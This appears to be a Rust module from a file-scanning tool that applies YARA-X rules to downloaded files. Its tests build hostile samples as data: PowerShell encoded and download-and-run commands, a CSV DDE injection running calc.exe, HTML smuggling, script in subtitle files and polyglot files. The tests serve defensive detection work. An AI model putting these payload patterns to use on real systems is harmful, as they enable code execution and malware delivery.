//! Regras YARA (yara-x, da VirusTotal, em Rust puro) sobre o conteúdo de cada arquivo.
//!
//! As regras embutidas ficam em `regras/*.yar` e vão dentro do binário. Regras
//! extras podem ficar na pasta `SENTINELA_REGRAS` (padrão `/regras`): cada
//! `*.yar` ou `*.yara` é compilado sozinho primeiro e, se não compilar, fica de
//! fora com um aviso no log. Pasta ausente ou regra quebrada nunca derrubam a
//! sentinela.

use std::path::{Path, PathBuf};
use std::time::Duration;

use garimpo_comum::nomes;
use garimpo_comum::risco::{Categoria, Nivel};
use tracing::{error, warn};
use yara_x::{Compiler, MetaValue, Rules, ScanError, Scanner, SourceCode};

/// Regras embutidas, na ordem: `base.yar` define as regras privadas que as outras usam.
const EMBUTIDAS: &[(&str, &str)] = &[
    ("base.yar", include_str!("../regras/base.yar")),
    ("atalho.yar", include_str!("../regras/atalho.yar")),
    ("html.yar", include_str!("../regras/html.yar")),
    ("scripts.yar", include_str!("../regras/scripts.yar")),
    ("office.yar", include_str!("../regras/office.yar")),
    ("legendas.yar", include_str!("../regras/legendas.yar")),
    ("poliglota.yar", include_str!("../regras/poliglota.yar")),
];

const ESPACO_EMBUTIDAS: &str = "garimpo";
/// Até este tamanho o arquivo é conferido inteiro.
const LIMITE_INTEIRO: u64 = 512 << 20;
/// Arquivo maior: só este começo, para não carregar gigabytes na memória.
const LIMITE_PARCIAL: u64 = 64 << 20;
const PRAZO: Duration = Duration::from_secs(60);
const MAX_ARQUIVOS_EXTRAS: usize = 500;
const MAX_TAMANHO_EXTRA: u64 = 8 << 20;
/// Regras que casaram e viram motivo; o resto é só contado.
const MAX_MOTIVOS: usize = 8;

pub struct Regras {
    regras: Rules,
    /// Regras públicas (as privadas são só apoio e não contam).
    pub embutidas: usize,
    pub extras: usize,
    /// Arquivos extras que ficaram de fora.
    pub ignorados: usize,
}

struct Achado {
    regra: String,
    descricao: Option<String>,
    nivel: Nivel,
}

fn compilador<'a>() -> Compiler<'a> {
    let mut c = Compiler::new();
    // Regra extra não lê outros arquivos do disco.
    c.enable_includes(false);
    for variavel in ["garimpo_categoria", "garimpo_extensao"] {
        if let Err(e) = c.define_global(variavel, "") {
            error!("variável {variavel} não foi definida para as regras: {e}");
        }
    }
    c
}

impl Regras {
    /// Compila as embutidas e as extras de `pasta_extras`. Nunca falha.
    pub fn carregar(pasta_extras: &Path) -> Regras {
        let mut c = compilador();
        c.new_namespace(ESPACO_EMBUTIDAS);
        for (nome, fonte) in EMBUTIDAS {
            if let Err(e) = c.add_source(SourceCode::from(*fonte).with_origin(*nome)) {
                error!("regra embutida {nome} não compilou: {}", resumo_do_erro(&e, fonte));
            }
        }

        let mut ignorados = 0usize;
        for (i, (nome, fonte)) in ler_extras(pasta_extras, &mut ignorados).iter().enumerate() {
            // Sozinho antes: um arquivo com erro fica de fora por inteiro.
            if let Err(e) = compilador().add_source(SourceCode::from(fonte.as_str()).with_origin(nome.as_str())) {
                warn!("regra extra {nome} ignorada: {}", resumo_do_erro(&e, fonte));
                ignorados += 1;
                continue;
            }
            c.new_namespace(&format!("extra_{i}"));
            if let Err(e) = c.add_source(SourceCode::from(fonte.as_str()).with_origin(nome.as_str())) {
                warn!("regra extra {nome} ignorada: {}", resumo_do_erro(&e, fonte));
                ignorados += 1;
            }
        }

        let regras = c.build();
        let contar = |extras: bool| {
            regras
                .iter()
                .filter(|r| !r.is_private() && (r.namespace() != ESPACO_EMBUTIDAS) == extras)
                .count()
        };
        let (embutidas, extras) = (contar(false), contar(true));
        Regras { regras, embutidas, extras, ignorados }
    }

    /// Confere o arquivo. Devolve os achados com o nível de cada um.
    pub fn verificar(&self, caminho: &Path, tamanho: u64, categoria: Categoria, ext: &str) -> Vec<(Nivel, String)> {
        self.verificar_com_limites(caminho, tamanho, categoria, ext, LIMITE_INTEIRO, LIMITE_PARCIAL)
    }

    fn scanner(&self, categoria: Categoria, ext: &str) -> Scanner<'_> {
        let mut s = Scanner::new(&self.regras);
        s.set_timeout(PRAZO);
        let _ = s.set_global("garimpo_categoria", nome_da_categoria(categoria).as_str());
        let _ = s.set_global("garimpo_extensao", ext);
        s
    }

    fn verificar_com_limites(
        &self,
        caminho: &Path,
        tamanho: u64,
        categoria: Categoria,
        ext: &str,
        inteiro: u64,
        parcial: u64,
    ) -> Vec<(Nivel, String)> {
        let mut scanner = self.scanner(categoria, ext);
        let mut so_o_comeco = tamanho > inteiro;
        if so_o_comeco {
            scanner.max_scan_size(parcial as usize);
        }
        let mut resultado = varrer(&mut scanner, caminho);
        if let Err(ScanError::MapError { .. }) = resultado {
            // Sem mapear o arquivo, só o começo vai para a memória.
            scanner.use_mmap(false).max_scan_size(parcial as usize);
            so_o_comeco = tamanho > parcial;
            resultado = varrer(&mut scanner, caminho);
        }

        let mut problemas = Vec::new();
        match resultado {
            Ok(achados) => problemas.extend(motivos(achados)),
            Err(ScanError::Timeout) => problemas.push((
                Nivel::Revisao,
                format!("a verificação YARA passou de {} s e foi interrompida", PRAZO.as_secs()),
            )),
            Err(e) => problemas.push((
                Nivel::Revisao,
                format!("a verificação YARA falhou: {}", nomes::limpar_texto(&e.to_string(), 200).texto),
            )),
        }
        if so_o_comeco {
            problemas.push((
                Nivel::Livre,
                format!("arquivo grande: as regras YARA conferiram só os primeiros {}", tamanho_curto(parcial)),
            ));
        }
        problemas
    }
}

fn varrer(scanner: &mut Scanner<'_>, caminho: &Path) -> Result<Vec<Achado>, ScanError> {
    let resultado = scanner.scan_file(caminho)?;
    Ok(resultado.matching_rules().map(|r| achado(&r)).collect())
}

fn achado(r: &yara_x::Rule<'_, '_>) -> Achado {
    let mut descricao = None;
    let mut gravidade = None;
    for (chave, valor) in r.metadata() {
        if let MetaValue::String(texto) = valor {
            match chave {
                "descricao" => descricao = Some(texto.to_string()),
                // Regras públicas costumam vir em inglês.
                "description" if descricao.is_none() => descricao = Some(texto.to_string()),
                "gravidade" => gravidade = Some(texto.trim().to_lowercase()),
                _ => {}
            }
        }
    }
    // Sem gravidade, ou com uma que não se conhece: bloqueia.
    let nivel = match gravidade.as_deref() {
        Some("revisao") | Some("revisão") => Nivel::Revisao,
        _ => Nivel::Bloqueado,
    };
    Achado { regra: r.identifier().to_string(), descricao, nivel }
}

fn motivos(mut achados: Vec<Achado>) -> Vec<(Nivel, String)> {
    achados.sort_by(|a, b| b.nivel.cmp(&a.nivel));
    let total = achados.len();
    let mut saida: Vec<(Nivel, String)> = achados
        .iter()
        .take(MAX_MOTIVOS)
        .map(|a| {
            let regra = nomes::limpar_texto(&a.regra, 80).texto;
            let texto = match &a.descricao {
                Some(d) => format!("regra YARA: {regra} ({})", nomes::limpar_texto(d, 160).texto),
                None => format!("regra YARA: {regra}"),
            };
            (a.nivel, texto)
        })
        .collect();
    if total > MAX_MOTIVOS {
        let nivel = achados[MAX_MOTIVOS..].iter().map(|a| a.nivel).max().unwrap_or(Nivel::Revisao);
        saida.push((nivel, format!("e mais {} regras YARA", total - MAX_MOTIVOS)));
    }
    saida
}

/// Lê os `*.yar`/`*.yara` da pasta, em ordem de nome. Pasta ausente: nenhum.
fn ler_extras(pasta: &Path, ignorados: &mut usize) -> Vec<(String, String)> {
    let Ok(itens) = std::fs::read_dir(pasta) else { return Vec::new() };
    let mut candidatos: Vec<(String, PathBuf)> = itens
        .filter_map(|e| e.ok())
        .filter_map(|e| {
            let nome = e.file_name().to_string_lossy().into_owned();
            let ext = nomes::extensao(&nome);
            (!nome.starts_with('.') && (ext == "yar" || ext == "yara")).then(|| (nome, e.path()))
        })
        .collect();
    candidatos.sort();
    if candidatos.len() > MAX_ARQUIVOS_EXTRAS {
        warn!("{} arquivos de regras extras: só os primeiros {MAX_ARQUIVOS_EXTRAS} entram", candidatos.len());
        *ignorados += candidatos.len() - MAX_ARQUIVOS_EXTRAS;
        candidatos.truncate(MAX_ARQUIVOS_EXTRAS);
    }
    let mut fontes = Vec::new();
    for (nome, caminho) in candidatos {
        let nome = nomes::limpar_texto(&nome, 120).texto;
        // Só arquivo comum: link não é seguido.
        let ok = std::fs::symlink_metadata(&caminho).map(|m| m.is_file() && m.len() <= MAX_TAMANHO_EXTRA).unwrap_or(false);
        if !ok {
            warn!("regra extra {nome} ignorada: não é arquivo comum ou passa de {}", tamanho_curto(MAX_TAMANHO_EXTRA));
            *ignorados += 1;
            continue;
        }
        match std::fs::read(&caminho).map(String::from_utf8) {
            Ok(Ok(texto)) => fontes.push((nome, texto)),
            Ok(Err(_)) => {
                warn!("regra extra {nome} ignorada: não é texto UTF-8");
                *ignorados += 1;
            }
            Err(e) => {
                warn!("regra extra {nome} ignorada: {e}");
                *ignorados += 1;
            }
        }
    }
    fontes
}

/// Código, título e linha do primeiro erro, numa linha só.
fn resumo_do_erro(e: &yara_x::errors::CompileError, fonte: &str) -> String {
    let texto = nomes::limpar_texto(&format!("{} {}", e.code(), e.title()), 200).texto;
    let linha = e
        .labels()
        .next()
        .and_then(|l| fonte.get(..l.span().start()).map(|antes| antes.matches('\n').count() + 1));
    match linha {
        Some(n) => format!("{texto} (linha {n})"),
        None => texto,
    }
}

/// Nome da categoria como no JSON (`video`, `legenda`...), que as regras recebem.
fn nome_da_categoria(c: Categoria) -> String {
    serde_json::to_value(c).ok().and_then(|v| v.as_str().map(str::to_owned)).unwrap_or_default()
}

fn tamanho_curto(bytes: u64) -> String {
    if bytes >= 1 << 20 {
        format!("{} MiB", bytes >> 20)
    } else if bytes >= 1 << 10 {
        format!("{} KiB", bytes >> 10)
    } else {
        format!("{bytes} bytes")
    }
}

#[cfg(test)]
mod testes {
    use super::*;
    use std::io::Write;

    fn embutidas() -> Regras {
        Regras::carregar(Path::new("/caminho/que/nao/existe"))
    }

    /// Regras que casam com os dados, em memória.
    fn casam(r: &Regras, dados: &[u8], categoria: Categoria, ext: &str) -> Vec<String> {
        let mut s = r.scanner(categoria, ext);
        let res = s.scan(dados).expect("varredura");
        res.matching_rules().map(|m| m.identifier().to_string()).collect()
    }

    fn pasta_temporaria(nome: &str) -> PathBuf {
        let mut b = [0u8; 6];
        getrandom::getrandom(&mut b).unwrap();
        let p = std::env::temp_dir().join(format!("garimpo-teste-{nome}-{}", hex::encode(b)));
        std::fs::create_dir_all(&p).unwrap();
        p
    }

    fn largo(s: &str) -> Vec<u8> {
        s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect()
    }

    /// Montado em pedaços para o arquivo-fonte não conter as palavras inteiras.
    fn junta(partes: &[&str]) -> String {
        partes.concat()
    }

    #[test]
    fn embutidas_compilam_sem_erro() {
        let mut c = compilador();
        c.new_namespace(ESPACO_EMBUTIDAS);
        for (nome, fonte) in EMBUTIDAS {
            if let Err(e) = c.add_source(*fonte) {
                panic!("{nome}: {e}");
            }
        }
        let r = embutidas();
        assert!(r.embutidas >= 15, "só {} regras", r.embutidas);
        assert_eq!(r.extras, 0);
        assert_eq!(r.ignorados, 0);
    }

    #[test]
    fn atalho_que_abre_interpretador() {
        let r = embutidas();
        let mut lnk = vec![0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46];
        lnk.resize(0x4C, 0);
        lnk.extend(largo(&junta(&["C:\\Windows\\System32\\WindowsPower", "Shell\\v1.0\\power", "shell.exe"])));
        lnk.extend(largo(" -w hidden -nop"));
        assert!(casam(&r, &lnk, Categoria::Atalho, "lnk").contains(&"atalho_abre_interpretador".to_string()));
        // O mesmo texto sem o cabeçalho de atalho não é atalho.
        assert!(!casam(&r, &lnk[0x4C..], Categoria::Desconhecido, "").contains(&"atalho_abre_interpretador".to_string()));
    }

    #[test]
    fn html_que_monta_arquivo_escondido() {
        let r = embutidas();
        let pagina = format!(
            "<html><body><script>var d = \"UEsDBBQAAAAIA{}\"; var b = new Blob([atob(d)], {{type: 'application/zip'}});\n\
             var a = document.createElement('a'); a.href = URL.{}(b); a.download = 'fatura.zip'; a.click();</script></body></html>",
            "A".repeat(400),
            junta(&["create", "ObjectURL"])
        );
        assert!(casam(&r, pagina.as_bytes(), Categoria::Pagina, "html").contains(&"html_contrabando_de_arquivo".to_string()));
        // Página comum com Blob, sem arquivo embutido.
        let comum = "<html><script>const b = new Blob(['oi']); URL.createObjectURL(b);</script></html>";
        assert!(casam(&r, comum.as_bytes(), Categoria::Pagina, "html").is_empty());
    }

    #[test]
    fn scripts_escondidos_em_texto() {
        let r = embutidas();
        let ps = format!(
            "$x = 'SQBFAFgA'\n$s = [Text.Encoding]::Unicode.GetString([Convert]::{}($x))\n{} $s\n",
            junta(&["From", "Base64", "String"]),
            junta(&["ie", "x"])
        );
        assert!(casam(&r, ps.as_bytes(), Categoria::Texto, "txt").contains(&"script_base64_e_executa".to_string()));

        let cod = format!("{} -nop -w hidden -enc {}\r\n", junta(&["power", "shell.exe"]), "JABzAD0AJwBoAHQAdABwACcAOwAgAEkARQBYACAAJABzAA".repeat(2));
        assert!(casam(&r, cod.as_bytes(), Categoria::Texto, "nfo").contains(&"script_comando_codificado".to_string()));

        let vbs = format!("Set o = CreateObject(\"{}\")\r\no.Run \"notepad\", 0\r\n", junta(&["WScript", ".Shell"]));
        assert!(casam(&r, vbs.as_bytes(), Categoria::Desconhecido, "").contains(&"script_objetos_que_rodam_programas".to_string()));

        let baixa = format!("(New-Object {}).{}('http://exemplo.invalid/a')", junta(&["Net.", "WebClient"]), junta(&["Download", "File"]));
        assert!(casam(&r, baixa.as_bytes(), Categoria::Texto, "txt").contains(&"script_baixa_e_roda".to_string()));

        // O mesmo texto num livro não é script que roda.
        assert!(casam(&r, ps.as_bytes(), Categoria::Ebook, "mobi").is_empty());
    }

    #[test]
    fn office_com_objeto_dde_e_activex() {
        let r = embutidas();
        let rtf = b"{\\rtf1\\ansi{\\object\\objautlink\\objupdate\\rsltpict{\\*\\objclass Word.Document.8}}}";
        assert!(casam(&r, rtf, Categoria::Documento, "rtf").contains(&"office_rtf_carrega_objeto".to_string()));
        let modelo = b"{\\rtf1{\\*\\template http://exemplo.invalid/m.dot}}";
        assert!(casam(&r, modelo, Categoria::Documento, "rtf").contains(&"office_rtf_carrega_objeto".to_string()));

        let csv = format!("nome,valor\r\nteste,=cmd|' /C {}'!A0\r\n", junta(&["calc", ".exe"]));
        assert!(casam(&r, csv.as_bytes(), Categoria::Texto, "csv").contains(&"office_dde".to_string()));

        let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        let op = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
        for parte in ["[Content_Types].xml", "word/document.xml", "word/activeX/activeX1.xml"] {
            zip.start_file(parte, op).unwrap();
            zip.write_all(b"<x/>").unwrap();
        }
        let docx = zip.finish().unwrap().into_inner();
        assert!(casam(&r, &docx, Categoria::Documento, "docx").contains(&"office_activex_ou_macro_escondida".to_string()));
    }

    #[test]
    fn legenda_e_texto_com_script() {
        let r = embutidas();
        let srt = "1\r\n00:00:01,000 --> 00:00:02,000\r\nOi<script>fetch('http://exemplo.invalid')</script>\r\n";
        assert_eq!(casam(&r, srt.as_bytes(), Categoria::Legenda, "srt"), vec!["legenda_com_codigo_ativo"]);
        assert_eq!(casam(&r, srt.as_bytes(), Categoria::Texto, "txt"), vec!["texto_com_codigo_ativo"]);
        let ass = "[Script Info]\nTitle: x\n[Events]\nDialogue: 0,0:00:01.00,0:00:02.00,Default,,0,0,0,,<img src=x onerror=alert(1)>\n";
        assert!(casam(&r, ass.as_bytes(), Categoria::Legenda, "ass").contains(&"legenda_com_codigo_ativo".to_string()));
    }

    #[test]
    fn poliglotas() {
        let r = embutidas();
        let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        let op = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
        zip.start_file("leia.txt", op).unwrap();
        zip.write_all(b"oi").unwrap();
        let zip = zip.finish().unwrap().into_inner();

        let mut png = png_pequeno();
        png.extend_from_slice(&zip);
        assert!(casam(&r, &png, Categoria::Imagem, "png").contains(&"poliglota_compactado_escondido".to_string()));

        let mut jpg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0, 0x10, b'J', b'F', b'I', b'F', 0, 1];
        jpg.resize(600, 0x55);
        jpg.extend_from_slice(b"Rar!\x1a\x07\x00\xcf\x90\x73\x00\x00\x0d");
        assert!(casam(&r, &jpg, Categoria::Imagem, "jpg").contains(&"poliglota_compactado_escondido".to_string()));

        let mut srt = b"1\n00:00:01,000 --> 00:00:02,000\nOi\n\n".to_vec();
        srt.extend_from_slice(b"MZ\x90\x00");
        srt.extend_from_slice(junta(&["This program cannot ", "be run in DOS mode."]).as_bytes());
        assert!(casam(&r, &srt, Categoria::Legenda, "srt").contains(&"poliglota_programa_escondido".to_string()));

        // Um zip de verdade, com nome de zip, não é poliglota.
        assert!(casam(&r, &zip, Categoria::Compactado, "zip").is_empty());
    }

    fn png_pequeno() -> Vec<u8> {
        let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
        png.extend_from_slice(&[0, 0, 0, 13, b'I', b'H', b'D', b'R', 0, 0, 0, 1, 0, 0, 0, 1, 8, 6, 0, 0, 0, 0x1f, 0x15, 0xc4, 0x89]);
        png.extend_from_slice(&[0, 0, 0, 10, b'I', b'D', b'A', b'T', 0x78, 0x9c, 0x63, 0, 1, 0, 0, 5, 0, 1, 0x0d, 0x0a, 0x2d, 0xb4]);
        png.extend_from_slice(&[0, 0, 0, 0, b'I', b'E', b'N', b'D', 0xae, 0x42, 0x60, 0x82]);
        png
    }

    #[test]
    fn nao_dispara_em_conteudo_comum() {
        let r = embutidas();
        let srt = "1\r\n00:00:01,000 --> 00:00:04,000\r\n<i>Olá, tudo bem?</i>\r\n\r\n2\r\n00:00:05,000 --> 00:00:07,500\r\n<font color=\"#ffff00\">Vamos embora.</font>\r\n";
        assert!(casam(&r, srt.as_bytes(), Categoria::Legenda, "srt").is_empty());
        let ass = "[Script Info]\nScriptType: v4.00+\n[V4+ Styles]\nStyle: Default,Arial,20\n[Events]\nDialogue: 0,0:00:01.00,0:00:02.00,Default,,0,0,0,,{\\i1}Oi{\\i0} de novo\n";
        assert!(casam(&r, ass.as_bytes(), Categoria::Legenda, "ass").is_empty());
        let txt = "Notas do documentário.\nGravado em 2024, edição de som por fulano.\nVersão 1.0 - online em https://exemplo.invalid\n";
        assert!(casam(&r, txt.as_bytes(), Categoria::Texto, "txt").is_empty());
        assert!(casam(&r, &png_pequeno(), Categoria::Imagem, "png").is_empty());

        let pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n";
        assert!(casam(&r, pdf, Categoria::Pdf, "pdf").is_empty());

        // Cabeçalho de MKV seguido de bytes que imitam vídeo comprimido.
        let mut mkv = vec![0x1A, 0x45, 0xDF, 0xA3, 0x9F, 0x42, 0x86, 0x81, 0x01];
        let mut x: u32 = 0x1234_5678;
        for _ in 0..(1 << 20) {
            x ^= x << 13;
            x ^= x >> 17;
            x ^= x << 5;
            mkv.push(x as u8);
        }
        assert!(casam(&r, &mkv, Categoria::Video, "mkv").is_empty());
    }

    #[test]
    fn regras_extras_e_gravidade() {
        let pasta = pasta_temporaria("regras");
        std::fs::write(
            pasta.join("boas.yar"),
            "rule extra_revisao { meta: descricao = \"marca de teste\" gravidade = \"revisao\" strings: $a = \"marcador-revisao\" condition: $a }\n\
             rule extra_sem_gravidade { strings: $a = \"marcador-bloqueio\" condition: $a }\n",
        )
        .unwrap();
        std::fs::write(pasta.join("quebrada.yar"), "rule { isso nao compila").unwrap();
        std::fs::write(pasta.join("inclui.yara"), "include \"/etc/passwd\"\nrule tudo { condition: true }\n").unwrap();
        std::fs::write(pasta.join("leia.txt"), "rule tudo { condition: true }").unwrap();

        let r = Regras::carregar(&pasta);
        assert_eq!(r.extras, 2);
        assert_eq!(r.ignorados, 2);

        let alvo = pasta.join("alvo.bin");
        std::fs::write(&alvo, b"algo marcador-revisao algo").unwrap();
        let achados = r.verificar(&alvo, 26, Categoria::Desconhecido, "bin");
        assert_eq!(achados, vec![(Nivel::Revisao, "regra YARA: extra_revisao (marca de teste)".to_string())]);

        std::fs::write(&alvo, b"algo marcador-bloqueio algo").unwrap();
        let achados = r.verificar(&alvo, 27, Categoria::Desconhecido, "bin");
        assert_eq!(achados, vec![(Nivel::Bloqueado, "regra YARA: extra_sem_gravidade".to_string())]);
        let _ = std::fs::remove_dir_all(&pasta);
    }

    #[test]
    fn arquivo_grande_so_o_comeco() {
        let r = embutidas();
        let pasta = pasta_temporaria("grande");
        let caminho = pasta.join("legenda.srt");
        let mut tarde = "a".repeat(1500).into_bytes();
        tarde.extend_from_slice(b"<script>x</script>");
        std::fs::write(&caminho, &tarde).unwrap();
        let achados = r.verificar_com_limites(&caminho, tarde.len() as u64, Categoria::Legenda, "srt", 1024, 1024);
        assert_eq!(achados.len(), 1);
        assert_eq!(achados[0].0, Nivel::Livre);
        assert!(achados[0].1.contains("só os primeiros"));

        let mut cedo = b"<script>x</script>".to_vec();
        cedo.extend_from_slice("a".repeat(1500).as_bytes());
        std::fs::write(&caminho, &cedo).unwrap();
        let achados = r.verificar_com_limites(&caminho, cedo.len() as u64, Categoria::Legenda, "srt", 1024, 1024);
        assert!(achados.iter().any(|(n, m)| *n == Nivel::Bloqueado && m.contains("legenda_com_codigo_ativo")));
        let _ = std::fs::remove_dir_all(&pasta);
    }
}
